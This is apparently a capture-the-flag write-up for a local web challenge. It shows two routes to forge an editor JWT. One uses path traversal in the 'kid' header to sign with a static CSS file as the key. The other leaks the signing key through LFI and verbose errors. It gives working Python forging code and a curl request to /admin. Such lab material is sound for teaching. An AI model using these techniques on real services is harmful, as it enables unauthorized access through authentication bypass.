# Writeup

1. Attempt to read any aritcle. A popup will appear saying that the article is only avaliable for subscribers. Access the `/login` endpoint to claim a JWT with `reader` level access.
2. Use a [JWT Decoder](https://jwt.lannysport.net/) to inspect the JWT. Notice the `reader` role and the `kid` header pointing to `reader.key`. 

## Route A (JWT Signature Bypass via kid Path Traversal)

3. Sign a new key by pointing the `kid` header to a known, static location (such as `style.css`). Read [this article](https://www.invicti.com/web-application-vulnerabilities/jwt-signature-bypass-via-kid-path-traversal) for more details on the attack.

```python
import jwt, urllib.request

key = urllib.request.urlopen("http://localhost:8016/static/style.css").read()  # known bytes
token = jwt.encode(
    {"sub": "scoop", "role": "editor"},
    key,
    algorithm="HS256",
    headers={"kid": "../static/style.css"},   # traverse out of keys/ to the asset
)
print(token)
```

## Route B (LFI over Verbose Error Messages to Leak Actual Signing Key)

3. Absue verbose error messages and LFI over the `kid` header to disclose `app.py`. Forge a working admin JWT with the leaked key.

```python
EDITOR_KEY = b"ch-pr0t0type-edit0r-s1gn1ng-k3y-d0-n0t-sh1p"   # disclosed via LFI
token = jwt.encode(
    {"sub": "scoop", "role": "editor"},
    EDITOR_KEY,
    algorithm="HS256",
    headers={"kid": "editor.key"},
)
print(token)
```
## Final Step

4. Send the forged editor `JWT` to `/admin` to claim the flag.

`curl -b "token=<token>" http://localhost:8016/admin`